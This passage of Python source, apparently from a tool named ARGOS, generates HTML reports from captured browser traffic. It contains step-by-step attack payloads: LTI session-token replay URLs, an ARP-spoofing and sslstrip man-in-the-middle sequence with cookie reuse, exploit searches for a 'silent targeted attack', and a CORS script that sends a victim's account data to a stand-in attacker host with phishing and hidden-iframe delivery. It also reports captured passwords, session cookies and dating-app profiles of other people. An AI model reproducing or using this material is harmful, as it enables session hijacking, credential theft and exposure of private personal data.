                ott_domain = lti_ott[0].get("domains", ["?"])[0] if lti_ott[0].get("domains") else domain[0]
            repl_domains = []
            total_repl = 0
            if replicated_jwts:
                total_repl = sum(len(ja.get("domains", [])) for ja in replicated_jwts)
                for ja in replicated_jwts[:1]:
                    repl_domains = ja.get("domains", [])[:5]

            # Construir URL con valores reales
            dep_val = list(lti_endpoints)[:1] if lti_endpoints else []
            dep_str = dep_val[0][:50] if dep_val else "&lt;del JWT&gt;"
            launch_url = f"https://{domain[0]}/launch<br>"
            if ott_val:
                launch_url += f"?one_time_session_token={ott_val}…<br>"
            else:
                launch_url += "?one_time_session_token=&lt;TOKEN_DEL_JWT&gt;<br>"
            launch_url += f"&deployment_id={dep_str}"

            payload_html = payload_box(
                "Reutilización de token LTI — paso a paso",
                [
                    ("ARGOS capturó el token en el tráfico CDP",
                     f"Dominio: {ott_domain or domain[0]}<br>"
                     + (f"Token: {ott_val}…" if ott_val else "Ver claim one_time_session_token en el JWT")
                     + (f"<br>Expiración: {ott_exp}" if ott_exp else ""),
                     "pasivo"),
                    ("Construir la URL de acceso directo con los datos de ARGOS",
                     launch_url + "<br>Se pega DIRECTAMENTE en el navegador — no hace falta enviar formulario",
                     "url"),
                    ("El token se replica en múltiples dominios",
                     f"ARGOS detectó {total_repl} dominio(s) afectado(s)<br>"
                     + ("Dominios: " + ", ".join(repl_domains[:4]) if repl_domains else "Token en un solo dominio")
                     + "<br>Un robo en CUALQUIERA compromete TODOS",
                     "pasivo"),
                    ("Resultado: sesión LTI abierta sin pasar por Blackboard",
                     "No se necesita contraseña del LMS<br>"
                     "No se necesita cuenta en Blackboard<br>"
                     "El token funciona mientras no haya expirado",
                     None),
                ],
                tools=["Navegador (para abrir la URL directamente)"],
                where="url"
            )
        elif s["id"] == "4" and hsts_domains:
            d = hsts_domains[0] if hsts_domains else {}
            domain = d.get("domain", "&lt;dominio&gt;")
            cookie_names = d.get("cookie_names", ["&lt;cookie&gt;"])
            sec_count = d.get("cookies_no_secure", 0)
            payload_html = payload_box(
                "SSL stripping — paso a paso (requiere Evilginx/PUCK)",
                [
                    ("⚠️ REQUIERE posición MitM — ARGOS detecta la condición, NO ejecuta el ataque",
                     "Se necesita estar en la misma red WiFi que la víctima (campus, café, conferencia)<br>"
                     "ARGOS confirma que HSTS ausente + cookies sin Secure = vulnerable",
                     None),
                    ("Configurar el ataque MitM en Kali",
                     "# 1. Activar IP forwarding<br>"
                     "echo 1 &gt; /proc/sys/net/ipv4/ip_forward<br><br>"
                     "# 2. ARP spoofing (suplantar gateway)<br>"
                     f"arpspoof -i eth0 {domain[:40]} &lt;gateway_IP&gt;<br><br>"
                     "# 3. SSLstrip para degradar HTTPS → HTTP<br>"
                     "sslstrip --listen 8080<br><br>"
                     "# 4. Redirigir tráfico HTTP al sslstrip<br>"
                     "iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080",
                     "terminal"),
                    (f"La víctima navega sin advertencia (sin HSTS en {domain})",
                     f"ARGOS detectó {sec_count} cookie(s) sin flag Secure<br>"
                     f"Cookies afectadas: {', '.join(cookie_names)}<br>"
                     "Sin HSTS, el navegador acepta HTTP sin advertencia de seguridad",
                     "pasivo"),
                    ("Capturar las cookies en texto plano",
                     "sslstrip guarda todo en sslstrip.log<br>"
                     f"Buscar las cookies de sesión: {', '.join(cookie_names)}<br><br>"
                     "# Ver cookies capturadas<br>"
                     "cat sslstrip.log | grep -i cookie",
                     "terminal"),
                    ("Inyectar las cookies en el navegador del atacante",
                     f"# Usar las cookies robadas<br>"
                     f"curl -b '{', '.join(cookie_names)}=&lt;VALORES_CAPTURADOS&gt;' https://{domain}/<br><br>"
                     "# O en DevTools → Application → Cookies → pegar valores",
                     "browser"),
                    ("Resultado: sesión completa como la víctima",
                     "Sin HSTS + sin Secure = la cookie se envía por HTTP sin cifrar<br>"
                     "El atacante tiene la sesión completa sin contraseñas",
                     None),
                ],
                tools=["Kali Linux (o cualquier distro con arpspoof + sslstrip)", "dsniff (arpspoof)", "sslstrip", "iptables", "Navegador para inyectar cookies"],
                where="terminal"
            )
        elif s["id"] == "5" and (server_headers or cookie_tech or tech_paths):
            tech_str = ", ".join(cookie_tech) if cookie_tech else ""
            path_str = ", ".join(tech_paths) if tech_paths else ""
            stack_display = "<br>".join(filter(None, [tech_str, path_str])) or "Ver datos arriba"
            # Construir búsquedas de CVEs basadas en lo que ARGOS detectó
            cve_searches = []
            if "Blackboard" in tech_str or "Blackboard" in path_str:
                cve_searches.append("searchsploit blackboard learn")
            if "Java" in tech_str or "Tomcat" in tech_str:
                cve_searches.append("searchsploit apache tomcat")
            if "PHP" in tech_str or "PHP" in path_str:
                cve_searches.append("searchsploit php")
            if "ASP.NET" in tech_str or "ASP.NET" in path_str:
                cve_searches.append("searchsploit asp.net iis")
            cve_search_str = "<br>".join(f"# {s}" for s in cve_searches) if cve_searches else "# Buscar CVEs según el stack detectado arriba"
            payload_html = payload_box(
                "Enumeración de infraestructura — paso a paso (pasivo)",
                [
                    ("ARGOS ya capturó toda la información — no se necesita interacción activa",
                     "Todo viene del tráfico CDP pasivo — ningún escaneo activo",
                     "pasivo"),
                    ("Stack tecnológica detectada por ARGOS en el tráfico",
                     stack_display,
                     "pasivo"),
                    ("Con estos datos, buscar CVEs específicos para las versiones detectadas",
                     cve_search_str + "<br><br>"
                     "# Alternativas online:<br>"
                     "# https://www.cvedetails.com/<br>"
                     "# https://exploit-db.com/<br><br>"
                     "# Filtrar por CVSS &gt; 7.0 para alta probabilidad de éxito",
                     "terminal"),
                    ("Resultado: lista de exploits específicos con alta probabilidad de éxito",
                     "Sin esto: 100 exploits aleatorios, la mayoría fallan, mucho ruido<br>"
                     "Con ARGOS: 3-5 exploits dirigidos al stack exacto, 80% probabilidad<br>"
                     "Ataque silencioso y dirigido",
                     None),
                ],
                tools=["searchsploit / Exploit-DB (buscar CVEs)", "Navegador (cvedetails.com, exploit-db.com)"],
                where="pasivo"
            )
        elif s["id"] == "6" and wildcard_cors:
            wc_domain = wildcard_cors[:1] if wildcard_cors else ["&lt;dominio&gt;"]
            payload_html = payload_box(
                "Exfiltración via CORS + credenciales — paso a paso",
                [
                    ("Preparar servidor del atacante para recibir datos exfiltrados",
                     "# Servidor Python simple para capturar datos<br>"
                     "python3 -c \"from http.server import *; <br>"
                     "&nbsp;&nbsp;class H(BaseHTTPRequestHandler):<br>"
                     "&nbsp;&nbsp;&nbsp;&nbsp;def do_POST(s): print(s.rfile.read(int(s.headers['Content-Length'])))<br>"
                     "&nbsp;&nbsp;HTTPServer(('0.0.0.0',4444),H).serve_forever()\"<br><br>"
                     "# O con netcat<br>"
                     "ncat -lvnp 4444",
                     "terminal"),
                    ("Crear la página maliciosa con JavaScript",
                     f"&lt;script&gt;<br>"
                     f"fetch('https://{wc_domain[0]}/api/v1/users/me', {{<br>"
                     f"&nbsp;&nbsp;credentials: 'include'<br>"
                     f"}})<br>"
                     f".then(r =&gt; r.json())<br>"
                     f".then(data =&gt; {{<br>"
                     f"&nbsp;&nbsp;fetch('https://atacante.evil:4444/exfil', {{<br>"
                     f"&nbsp;&nbsp;&nbsp;&nbsp;method: 'POST',<br>"
                     f"&nbsp;&nbsp;&nbsp;&nbsp;body: JSON.stringify(data)<br>"
                     f"&nbsp;&nbsp;}})<br>"
                     f"}})<br>"
                     f"&lt;/script&gt;<br><br>"
                     "Se aloja en cualquier servidor web — no necesita HTTPS",
                     "archivo"),
                    ("Hacer que la víctima visite la página",
                     "Opciones:<br>"
                     "- Enlace en email de phishing<br>"
                     "- QR en cartel físico<br>"
                     "- iframe oculto en otra página (&lt;iframe src='evil.html' style='display:none'&gt;)<br>"
                     "- Mensaje por red social<br><br>"
                     "La víctima NO necesita instalar nada — solo visitar la URL",
                     "atacante"),
                    ("El navegador envía cookies automáticamente",
                     f"Access-Control-Allow-Origin permite el origen del atacante<br>"
                     f"Access-Control-Allow-Credentials: true → el navegador incluye cookies<br>"
                     f"El servidor responde con los datos — el atacante los lee en su servidor",
                     "pasivo"),
                    ("Resultado: datos de la víctima sin phishing, sin XSS, sin MitM",
                     "La víctima solo visitó una página — no introdujo contraseñas<br>"
                     "No hay ataque directo al servidor — todo lo hace el navegador de la víctima",
                     None),
                ],
                tools=["Servidor web para alojar la página (Python http.server, Apache, Nginx)", "Servidor para recibir datos exfiltrados (Python, Netcat)", "Dominio controlado por el atacante (o IP pública)"],
                where="atacante"
            )

        # ── Construir la card ──
        card_html = f'''
        <div class="scenario-card" style="border-left: 4px solid {color}; background: {bg};">
          <div class="scenario-header">
            <div class="scenario-title">
              <span class="sev-badge" style="background:{color}">{icon} {sev}</span>
              {s['id']}. {s['title']}
            </div>
            <div class="scenario-status">{status_badge}</div>
          </div>
          <div class="scenario-requirement">
            <strong>Requisito:</strong> {s['requires']}
          </div>
          <details class="scenario-details"{' open' if viable else ''}>
            <summary class="details-toggle">📋 Datos capturados y dependencias</summary>
            <div class="deps-section">
              {dep_html(s['deps'])}
            </div>
            {data_section if data_section else '<div class="no-data">Sin datos adicionales para este escenario en esta sesión</div>'}
          </details>
          {f'<details class="payload-details"><summary class="payload-toggle">⚔️ Ejemplo de ataque paso a paso</summary>{payload_html}</details>' if payload_html else ''}
        </div>'''
        scenario_cards.append(card_html)

    # ── Resumen ──
    viable = [s for s in scenarios if s["viable"]]
    viable_list = "".join(f'<li><strong>{s["id"]}. {s["title"]}</strong> ({s["severity"]})</li>' for s in viable)
    not_viable = [s for s in scenarios if not s["viable"]]
    not_viable_list = "".join(f'<li>{s["id"]}. {s["title"]} ({s["severity"]})</li>' for s in not_viable)

    html = f'''<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>ARGOS — Checklist de Escenarios de Ataque</title>
<style>
  * {{ box-sizing: border-box; margin: 0; padding: 0; }}
  body {{ font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #0f172a; color: #e2e8f0; padding: 20px; max-width: 960px; margin: 0 auto; }}
  h1 {{ color: #38bdf8; font-size: 1.5em; margin-bottom: 0.3em; }}
  h2 {{ color: #94a3b8; font-size: 1em; font-weight: 400; margin-bottom: 1.5em; }}
  .header-note {{ background: #1e293b; border: 1px solid #334155; border-radius: 8px; padding: 12px 16px; margin-bottom: 20px; font-size: 0.85em; line-height: 1.6; color: #94a3b8; }}
  .header-note strong {{ color: #f1f5f9; }}
  .summary {{ background: #1e293b; border: 1px solid #334155; border-radius: 8px; padding: 16px; margin-bottom: 24px; }}
  .summary h3 {{ color: #38bdf8; margin-bottom: 8px; font-size: 1em; }}
  .viable-list {{ color: #4ade80; }}
  .viable-list li {{ margin-bottom: 4px; }}
  .not-viable-list {{ color: #64748b; }}
  .not-viable-list li {{ margin-bottom: 2px; }}
  .scenario-card {{ border-radius: 8px; padding: 16px; margin-bottom: 16px; box-shadow: 0 2px 8px rgba(0,0,0,0.3); }}
  .scenario-header {{ display: flex; justify-content: space-between; align-items: center; margin-bottom: 8px; }}
  .scenario-title {{ font-size: 1.05em; font-weight: 600; color: #f1f5f9; display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }}
  .sev-badge {{ color: white; padding: 2px 8px; border-radius: 4px; font-size: 0.75em; font-weight: 700; white-space: nowrap; }}
  .badge-viable {{ background: #16a34a; color: white; padding: 2px 8px; border-radius: 4px; font-size: 0.75em; font-weight: 600; }}
  .badge-not-viable {{ background: #475569; color: #94a3b8; padding: 2px 8px; border-radius: 4px; font-size: 0.75em; }}
  .scenario-requirement {{ font-size: 0.85em; color: #94a3b8; margin-bottom: 12px; padding: 6px 10px; background: rgba(0,0,0,0.2); border-radius: 4px; }}
  .scenario-requirement strong {{ color: #cbd5e1; }}
  .deps-section {{ margin: 8px 0; }}
  .dep {{ padding: 4px 0; font-size: 0.88em; line-height: 1.5; }}
  .dep-icon {{ margin-right: 6px; }}
  .dep-text {{ color: #cbd5e1; }}
  .data-table {{ margin: 10px 0 10px 24px; border-left: 2px solid #334155; padding-left: 12px; }}
  .data-row {{ display: grid; grid-template-columns: 180px 1fr 1fr; gap: 4px 8px; padding: 4px 0; font-size: 0.82em; border-bottom: 1px solid rgba(51,65,85,0.5); }}
  .data-label {{ color: #38bdf8; font-weight: 600; white-space: nowrap; }}
  .data-value {{ color: #e2e8f0; word-break: break-all; }}
  .data-source {{ color: #64748b; font-style: italic; }}
  .no-data {{ color: #64748b; font-size: 0.85em; font-style: italic; padding: 8px 0; }}
  details {{ margin: 8px 0; }}
  summary {{ cursor: pointer; font-weight: 600; font-size: 0.9em; color: #38bdf8; padding: 4px 0; }}
  summary:hover {{ color: #7dd3fc; }}
  .details-toggle {{ list-style: none; }}
  .details-toggle::-webkit-details-marker {{ display: none; }}
  .details-toggle::before {{ content: "▶ "; font-size: 0.8em; }}
  details[open] > .details-toggle::before {{ content: "▼ "; }}
  .payload-toggle {{ list-style: none; }}
  .payload-toggle::-webkit-details-marker {{ display: none; }}
  .payload-toggle::before {{ content: "▶ "; font-size: 0.8em; }}
  details[open] > .payload-toggle::before {{ content: "▼ "; }}
  .payload-box {{ background: #0c1524; border: 1px solid #1e3a5f; border-radius: 8px; padding: 14px; margin: 10px 0; }}
  .payload-title {{ font-size: 0.95em; font-weight: 700; color: #f97316; margin-bottom: 10px; }}
  .tools-box {{ background: #1a1a2e; border: 1px solid #2d2d44; border-radius: 6px; padding: 10px 14px; margin: 10px 0; }}
  .tools-title {{ color: #f59e0b; font-size: 0.88em; font-weight: 600; margin-bottom: 6px; }}
  .tools-list {{ list-style: none; padding-left: 4px; }}
  .tools-list li {{ color: #cbd5e1; font-size: 0.82em; padding: 2px 0; padding-left: 16px; position: relative; }}
  .tools-list li::before {{ content: "▸"; position: absolute; left: 0; color: #f59e0b; }}
  .where-main {{ background: #1e293b; border-left: 3px solid #38bdf8; padding: 8px 12px; margin: 8px 0; font-size: 0.85em; color: #7dd3fc; border-radius: 0 4px 4px 0; }}
  .step {{ display: flex; gap: 10px; margin-bottom: 10px; align-items: flex-start; }}
  .step-num {{ background: #1e3a5f; color: #7dd3fc; border-radius: 50%; min-width: 24px; height: 24px; display: flex; align-items: center; justify-content: center; font-size: 0.75em; font-weight: 700; flex-shrink: 0; }}
  .step-content {{ flex: 1; }}
  .step-label {{ color: #e2e8f0; font-size: 0.88em; margin-bottom: 4px; }}
  .step-where {{ background: #334155; color: #7dd3fc; font-size: 0.72em; font-weight: 600; padding: 1px 6px; border-radius: 3px; margin-left: 6px; vertical-align: middle; white-space: nowrap; }}
  .step-code {{ background: #0a0f1a; border: 1px solid #1e3a5f; border-radius: 4px; padding: 6px 10px; font-size: 0.82em; color: #a5f3fc; overflow-x: auto; }}
  .step-code code {{ color: #a5f3fc; font-family: 'Cascadia Code', 'Fira Code', monospace; white-space: pre-wrap; }}
  .footer {{ text-align: center; color: #475569; font-size: 0.8em; margin-top: 30px; padding-top: 16px; border-top: 1px solid #1e293b; }}
  @media print {{
    body {{ background: white; color: #111; }}
    .scenario-card {{ background: white !important; border: 1px solid #ccc; box-shadow: none; }}
    .scenario-title {{ color: #111; }}
    .dep-text, .step-label, .data-value {{ color: #333; }}
    .sev-badge {{ color: white; }}
    .payload-box, .tools-box, .step-code {{ background: #f5f5f5; border-color: #ccc; }}
    .step-code code, .payload-title, .tools-title {{ color: #333; }}
    .step-where {{ background: #eee; color: #555; }}
    .step-num {{ background: #ddd; color: #333; }}
    .where-main {{ background: #f0f0f0; color: #333; border-left-color: #999; }}
    .data-label {{ color: #0066cc; }}
    .data-source {{ color: #888; }}
    .header-note, .summary {{ background: #f5f5f5; border-color: #ccc; }}
    .header-note strong, .summary h3 {{ color: #333; }}
    .no-data {{ color: #999; }}
    a {{ color: #0066cc; }}
  }}
</style>
</head>
<body>
<h1>🔍 ARGOS — Checklist de Escenarios de Ataque</h1>
<h2>Análisis de tráfico CDP — Dependencias y vectores explotables</h2>

<div class="header-note">
  <strong>Cada escenario tiene DEPENDENCIAS:</strong> si encuentro X, busco Y en el mismo dominio.<br>
  <strong>Los datos del objetivo NO aparecen aquí</strong> — lo que importa es que la infraestructura LOS EXPONE, no su contenido.<br>
  <strong>ARGOS captura vía CDP.</strong> Cuando un escenario requiere posición MitM (SSL stripping), se indica explícitamente.
</div>

<div class="summary">
  <h3>Resumen: {len(viable)}/{len(scenarios)} escenarios viables</h3>
  <div style="display: flex; gap: 30px;">
    <div>
      <div style="color: #4ade80; font-size: 0.85em; margin-bottom: 4px;">✅ Viables con datos de esta sesión:</div>
      <ul class="viable-list">{viable_list}</ul>
    </div>
    <div>
      <div style="color: #64748b; font-size: 0.85em; margin-bottom: 4px;">No aplicables:</div>
      <ul class="not-viable-list">{not_viable_list}</ul>
    </div>
  </div>
</div>

{"".join(scenario_cards)}

<div class="footer">
  ARGOS — Checklist de Escenarios de Ataque · Generado automáticamente · {datetime.now().strftime("%Y-%m-%d %H:%M")}
</div>
</body>
</html>'''

    # ── Escribir HTML ──
    for base_dir in [OUTPUT_DIR] + ([session_dir] if session_dir else []):
        html_path = base_dir / "attack_checklist.html"
        try:
            with open(html_path, "w", encoding="utf-8") as f:
                f.write(html)
        except Exception:
            pass


def generate_html(findings, security_findings, storage_findings, session_dir=None,
                   dating_profiles=None, pw_findings=None, target_label=None):
    import base64

    def _decode_jwt(token):
        try:
            parts = token.split(".")
            if len(parts) < 2:
                return None
            pad = parts[1] + "=" * (-len(parts[1]) % 4)
            return json.loads(base64.urlsafe_b64decode(pad).decode("utf-8", errors="replace"))
        except Exception:
            return None

    ts = datetime.now().strftime("%Y-%m-%d %H:%M")
    _trf_cookie = "Cookie de sesión"
    own     = [f for f in findings if f.get("ownership") == "own"   and f.get("type") != _trf_cookie]
    exposed = [f for f in findings if f.get("ownership") == "exposed" and f.get("type") != _trf_cookie]

    BADGE = {
        "CRITICO": ("crit",  "#7b0000", "#ff4444"),
        "ALTO":    ("high",  "#5c1a00", "#ff8c00"),
        "MEDIO-ALTO": ("medh", "#3a2600", "#ffd700"),
        "MEDIO":   ("med",   "#1a2a00", "#8bc34a"),
        "BAJO-MEDIO": ("lowm","#1a1a2e", "#7986cb"),
        "BAJO":    ("low",   "#1a1a1a", "#757575"),
        "MUY BAJO":("vlow",  "#111",    "#444"),
        "IGNORAR": ("ign",   "#0d0d0d", "#333"),
        "INFO":    ("info",  "#001a2e", "#29b6f6"),
    }

    def badge(val):
        _, bg, fg = BADGE.get(val, ("", "#222", "#aaa"))
        return f'<span style="background:{bg};color:{fg};padding:2px 8px;border-radius:3px;font-size:11px;font-weight:bold">{val}</span>'

    def score_color(s):
        if s >= 8: return "#ff4444"
        if s >= 6: return "#ff8c00"
        if s >= 4: return "#ffd700"
        return "#757575"

    def severity_to_label(sev, typ, score):
        """Deriva el label de severidad del patrón, con overrides lógicos."""
        # Contraseñas propias → siempre CRITICO
        if "contraseña" in typ.lower() or "password" in typ.lower():
            return "CRITICO"
        # Cookies de sesión propias → ALTO
        if "cookie" in typ.lower() and "sesión" in typ.lower():
            return "ALTO"
        # Usar la severidad del patrón como base
        sev_map = {
            "critical": "CRITICO",
            "own_session": "ALTO",
            "high": "ALTO",
            "medium": "MEDIO",
            "medium-high": "MEDIO-ALTO",
            "low": "BAJO",
            "info": "INFO",
        }
        label = sev_map.get(sev, "")
        if label:
            return label
        # Fallback basado en score
        if score >= 9: return "CRITICO"
        if score >= 7: return "ALTO"
        if score >= 5: return "MEDIO-ALTO"
        if score >= 3: return "BAJO"
        return "INFO"

    rows_own, rows_exp = [], []
    for f in sorted(own, key=lambda x: -x.get("score", 0)):
        typ = f.get("type",""); val = f.get("value",""); sc = f.get("score",0)
        url = f.get("url",""); ts2 = f.get("timestamp","")
        sev = f.get("severity",""); src = f.get("source","")
        val_disp = f.get("value_display", val[:120] + ("…" if len(val) > 120 else ""))
        url_disp = f.get("url_display", url[:100] + ("…" if len(url) > 100 else ""))
        is_pw  = "contraseña" in typ.lower() or "password" in typ.lower()
        is_tok = "cookie" in typ.lower() and "sesión" in typ.lower()
        label  = severity_to_label(sev, typ, sc)
        jwt_p  = _decode_jwt(val) if "jwt" in typ.lower() else None
        jwt_html = ""
        if jwt_p:
            jwt_html = f'<pre style="background:#0a0a0a;padding:6px;font-size:10px;color:#80cbc4;margin:4px 0;border-left:2px solid #00897b">{json.dumps(jwt_p, indent=2, ensure_ascii=False)}</pre>'
        warn = '<span style="color:#ff4444;font-weight:bold"> ⚠ CREDENCIAL PROPIA CAPTURADA</span>' if is_pw else ""
        src_html = f'<span style="color:#888;font-size:10px">{src}</span>' if src else '<span style="color:#333">—</span>'
        sev_html = badge(sev.upper()) if sev else ""
        # Valor completo en title (hover), preview corto visible
        # Escapar comillas en atributos HTML para evitar ruptura
        val_esc = val.replace("&", "&amp;").replace('"', "&quot;").replace("<", "&lt;").replace(">", "&gt;")
        url_esc = url.replace("&", "&amp;").replace('"', "&quot;").replace("<", "&lt;").replace(">", "&gt;")
        if len(val) > 120:
            val_cell = '<span title="' + val_esc + '" style="cursor:help">' + val_disp + '</span>'
        else:
            val_cell = val_disp
        if len(url) > 100:
            url_cell = '<span title="' + url_esc + '" style="cursor:help">' + url_disp + '</span>'
        else:
            url_cell = url_disp
        rows_own.append(f"""<tr>
          <td style="color:{score_color(sc)};font-weight:bold">{sc}/10</td>
          <td>{typ}{warn}</td>
          <td style="word-break:break-all;font-family:monospace;font-size:12px">{val_cell}</td>
          <td>{sev_html}</td>
          <td>{src_html}</td>
          <td>{badge(label)}</td>
          <td style="font-size:11px;color:#666;word-break:break-all">{url_cell}</td>
          <td style="font-size:11px;color:#555">{ts2}</td>
        </tr>""")
        if jwt_html:
            rows_own.append("<tr><td colspan='8'>" + jwt_html + "</td></tr>")

    for f in sorted(exposed, key=lambda x: -x.get("score", 0)):
        typ = f.get("type",""); val = f.get("value",""); sc = f.get("score",0)
        url = f.get("url",""); expl = f.get("explain",""); ts2 = f.get("timestamp","")
        sev = f.get("severity",""); src = f.get("source","")
        val_disp = f.get("value_display", val[:120] + ("…" if len(val) > 120 else ""))
        url_disp = f.get("url_display", url[:100] + ("…" if len(url) > 100 else ""))
        is_fp = f.get("fp_suspect", False); fp_reason = f.get("fp_reason", "")
        fp_html = f'<br><span style="color:#888;font-size:10px">⚠ FP: {fp_reason}</span>' if is_fp else ""
        is_jwt = "jwt" in typ.lower(); is_email = "email" in typ.lower()
        label = severity_to_label(sev, typ, sc)
        jwt_p = _decode_jwt(val) if is_jwt else None
        jwt_html = ""
        if jwt_p:
            jwt_html = f'<pre style="background:#0a0a0a;padding:6px;font-size:10px;color:#80cbc4;margin:4px 0;border-left:2px solid #00897b">{json.dumps(jwt_p, indent=2, ensure_ascii=False)}</pre>'
        src_html = f'<span style="color:#888;font-size:10px">{src}</span>' if src else '<span style="color:#333">—</span>'
        sev_html = badge(sev.upper()) if sev else ""
        expl_html = f'<span style="color:#aaa;font-size:11px">{expl[:150]}</span>{fp_html}' if expl else (fp_html if is_fp else "")
        # Valor completo en title (hover), preview corto visible
        val_esc = val.replace("&", "&amp;").replace('"', "&quot;").replace("<", "&lt;").replace(">", "&gt;")
        url_esc = url.replace("&", "&amp;").replace('"', "&quot;").replace("<", "&lt;").replace(">", "&gt;")
        if len(val) > 120:
            val_cell = '<span title="' + val_esc + '" style="cursor:help">' + val_disp + '</span>'
        else:
            val_cell = val_disp
        if len(url) > 100:
            url_cell = '<span title="' + url_esc + '" style="cursor:help">' + url_disp + '</span>'
        else:
            url_cell = url_disp
        rows_exp.append(f"""<tr style="{'opacity:0.5' if is_fp else ''}">
          <td style="color:{score_color(sc)};font-weight:bold">{sc}/10{'<br><span style="font-size:9px;color:#888">FP</span>' if is_fp else ''}</td>
          <td>{typ}</td>
          <td style="word-break:break-all;font-family:monospace;font-size:12px">{val_cell}</td>
          <td>{sev_html}</td>
          <td>{src_html}</td>
          <td>{badge(label)}</td>
          <td style="font-size:11px;color:#666;word-break:break-all">{url_cell}</td>
          <td>{expl_html}</td>
          <td style="font-size:11px;color:#555">{ts2}</td>
        </tr>""")
        if jwt_html:
            rows_exp.append("<tr><td colspan='9'>" + jwt_html + "</td></tr>")

    # headers agrupados
    from collections import defaultdict
    CDN_KW = ["cdn","static","nr-data","bam.","ally.ac","beamer","blackboardcdn",
               "googletagmanager","analytics","doubleclick","googleapis"]
    by_dom = defaultdict(list)
    for s in security_findings:
        try: d = urlparse(s.get("url","")).netloc
        except Exception: d = "?"
        by_dom[d].append(s)

    def is_cdn(d):
        dl = d.lower()
        return any(k in dl for k in CDN_KW)

    target_rows, cdn_rows = [], []
    # Contexto de cookies para cabeceras del HTML
    all_cookies = [sf for sf in storage_findings if sf.get("type") == "cookie"]
    for dom, items in by_dom.items():
        rows = []
        # Contexto de cookies para este dominio
        dom_cookies = []
        for c in all_cookies:
            cdom = c.get("domain", "").lstrip(".")
            if dom and cdom and (dom in cdom or cdom in dom or
                ".".join(dom.split(".")[-2:]) == ".".join(cdom.split(".")[-2:])):
                dom_cookies.append(c)
        session_no_httponly = [c for c in dom_cookies if c.get("cookie_criticality") == "CRITICO"]
        session_with_httponly = [c for c in dom_cookies if c.get("severity") == "own_session" and c.get("httpOnly", False)]
        cookie_ctx_html = ""
        if not is_cdn(dom) and dom_cookies:
            ctx_parts = []
            if session_no_httponly:
                ctx_parts.append(f'<span style="color:#ff4444">⚠ {len(session_no_httponly)} cookie(s) de sesión SIN HttpOnly</span>')
            if session_with_httponly:
                ctx_parts.append(f'<span style="color:#4CAF50">✓ {len(session_with_httponly)} cookie(s) de sesión CON HttpOnly</span>')
            if ctx_parts:
                cookie_ctx_html = '<div style="font-size:10px;color:#888;margin:2px 6px">' + ' · '.join(ctx_parts) + '</div>'
        for s in items:
            sev = s.get("severity","low")
            c = "#ff4444" if sev=="high" else ("#ff8c00" if sev=="medium" else "#555")
            ic = "✗" if s["type"]=="missing_header" else "~"
            rows.append(f'<tr><td style="color:{c}">{ic}</td><td>{s["label"]}</td><td style="font-size:11px;color:#777">{s["why"]}</td></tr>')
        block = f"""<details style="margin:6px 0">
          <summary style="cursor:pointer;padding:4px 8px;background:#111;color:#aaa;list-style:none">
            {'<span style="color:#ff4444">⚠</span>' if not is_cdn(dom) else '<span style="color:#333">○</span>'}
            <b>{dom}</b> &nbsp; <span style="color:#555;font-size:11px">{len(items)} fallos</span>
            {'&nbsp;<span style="background:#1a1a1a;color:#444;font-size:10px;padding:1px 5px;border-radius:2px">CDN/TERCERO — IGNORAR</span>' if is_cdn(dom) else ''}
          </summary>
          {cookie_ctx_html}
          <table style="width:100%;border-collapse:collapse;font-size:12px">{''.join(rows)}</table>
        </details>"""
        (cdn_rows if is_cdn(dom) else target_rows).append(block)

    # cookies — triaje por criticidad real
    CRIT_COLORS = {
        "CRITICO": ("#ff4444", "#7b0000"),
        "ALTO":    ("#ff8c00", "#5c1a00"),
        "MEDIO":   ("#ffd700", "#3a2600"),
        "BAJO":    ("#757575", "#1a1a1a"),
        "INFO":    ("#333333", "#111111"),
    }
    cookie_rows = []
    for sf in storage_findings:
        crit = sf.get("cookie_criticality", "BAJO")
        cat = crit
        fg, bg = CRIT_COLORS.get(crit, ("#757575", "#1a1a1a"))
        col = fg
        triage = sf.get("cookie_triage", "")
        flags = "".join(f'<span style="color:#ff8c00;font-size:10px"> ⚠{fl}</span><br>' for fl in sf.get("flags",[]))
        # Valor de cookie visible (con truncado + hover para valor completo)
        cv = sf.get("value", sf.get("value_preview", ""))
        cv_disp = cv[:80] + ("…" if len(cv) > 80 else "")
        cv_esc = cv.replace("&", "&amp;").replace('"', "&quot;").replace("<", "&lt;").replace(">", "&gt;")
        if len(cv) > 80:
            cv_cell = '<span title="' + cv_esc + '" style="cursor:help;border-bottom:1px dotted #555">' + cv_disp + '</span>'
        else:
            cv_cell = cv_disp if cv else '<span style="color:#333">—</span>'
        # Tooltip con triaje
        triage_html = f' <span style="font-size:10px;color:#888" title="{triage}">ℹ</span>' if triage else ''
        cookie_rows.append(f"""<tr>
          <td style="color:{col};font-weight:bold">{badge(cat)}{triage_html}</td>
          <td style="font-family:monospace;font-size:12px">{sf.get('label','')}</td>
          <td style="font-family:monospace;font-size:11px;word-break:break-all;max-width:400px">{cv_cell}</td>
          <td style="font-size:11px;color:#666">{sf.get('domain','')}</td>
          <td style="font-size:10px">{flags or '<span style="color:#27ae60">OK</span>'}</td>
        </tr>""")

    summ = {
        "own_creds": len(own), "exposed": len(exposed),
        "headers": len(security_findings), "cookies": len(storage_findings),
    }
    n_crit = sum(1 for f in findings if "contraseña" in f.get("type","").lower() or "password" in f.get("type","").lower())
    n_jwt  = sum(1 for f in findings if "jwt" in f.get("type","").lower())
    dp = dating_profiles or []
    pw = pw_findings or []
    target_html = f" &nbsp;·&nbsp; {target_label}" if target_label else ""

    # ── Secciones adicionales del HTML (construidas fuera del f-string principal) ──
    dating_section = ""
    if dp:
        dp_rows = []
        for p in dp:
            dist_val = p.get('distance_mi') or p.get('distance_m', '?')
            dist_unit = ' mi' if p.get('distance_mi') else ('m' if p.get('distance_m') else '')
            bio_preview = (p.get('bio') or '')[:80]
            dp_rows.append(f'<tr>'
                f'<td>{p.get("app","?").upper()}</td>'
                f'<td>{p.get("role","?")}</td>'
                f'<td style="color:#d2a8ff">{p.get("name","?")}</td>'
                f'<td>{p.get("age","?")}</td>'
                f'<td style="font-size:11px;color:#888">{bio_preview}</td>'
                f'<td>{dist_val}{dist_unit}</td>'
                f'</tr>')
        dating_section = (
            f'<h2>5. PERFILES DE CITAS ({len(dp)} capturados)</h2>\n'
            f'<table>\n'
